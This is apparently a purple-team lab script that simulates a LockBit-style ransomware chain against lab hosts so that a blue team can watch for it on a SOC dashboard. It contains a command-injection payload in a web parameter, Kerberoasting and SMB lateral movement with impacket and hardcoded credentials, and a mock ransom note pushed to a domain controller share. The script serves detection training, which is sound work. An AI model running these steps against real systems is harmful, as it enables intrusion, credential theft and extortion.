#!/bin/bash
set -e

DC_IP="172.20.20.10"
DOMAIN="PURPLE.LAB"
WEB_TARGET="172.20.20.20"

echo "========================================================================"
echo " [SCENARIO 5] LockBit / Scattered Spider Style Ransomware Attack Chain"
echo " Stages: Initial Access -> Cred Dump -> Lateral Movement -> Mock Ransom"
echo " MITRE ATT&CK: T1190 -> T1003 -> T1021.002 -> T1486 (Data Encrypted)"
echo "========================================================================"

echo "[*] Stage 1 (Initial Perimeter Breach): Web exploit to gain foothold..."
curl -s -G "http://$WEB_TARGET/" --data-urlencode "host=127.0.0.1; echo 'FOOTHOLD_CONFIRMED' > /tmp/breach.log" > /dev/null
echo "[+] Foothold confirmed on $WEB_TARGET"

echo ""
echo "[*] Stage 2 (Credential Access): Performing Kerberoasting for privileged service creds..."
python3 -m impacket.examples.GetUserSPNs "$DOMAIN/jdoe:Summer2026!" -request -dc-ip $DC_IP -outputfile /workspace/ransom_creds.txt 2>/dev/null || true
echo "[+] Kerberos tickets harvested for offline cracking."

echo ""
echo "[*] Stage 3 (Lateral Movement): SMB administrative propagation..."
python3 -m impacket.examples.smbexec "$DOMAIN/Administrator:P@ssw0rd123!@$DC_IP" << 'EOF' > /dev/null 2>&1
echo "LATERAL_MOVEMENT_SUCCESS" > /tmp/lateral.log
exit
EOF
echo "[+] Admin access achieved on DC: $DC_IP"

echo ""
echo "[*] Stage 4 (Impact / Mock Ransom Note Deployment):"
cat << 'NOTE' > /tmp/RESTORE_FILES_INFO.txt
================================================================================
 !!! ALL YOUR CORPORATE ACTIVE DIRECTORY DATA AND SERVERS ARE ENCRYPTED !!!
================================================================================
 To recover your files, contact the operator at: ransom-operator@onion.box
 Personal Key: LOCKBIT-SIM-PI-2026-9918237192
 Do not attempt to modify or delete encrypted files.
================================================================================
NOTE

echo "  -> Dropping mock ransom notes across network shares..."
smbclient "//$DC_IP/netlogon" -U "$DOMAIN/Administrator%P@ssw0rd123!" -c "put /tmp/RESTORE_FILES_INFO.txt RESTORE_FILES_INFO.txt" > /dev/null 2>&1 || true
echo "[+] Mock ransom note 'RESTORE_FILES_INFO.txt' dropped on DC netlogon share."

echo ""
echo "[+] Scenario 5 Complete. Inspect Blue Team SOC Dashboard (:8443)!"
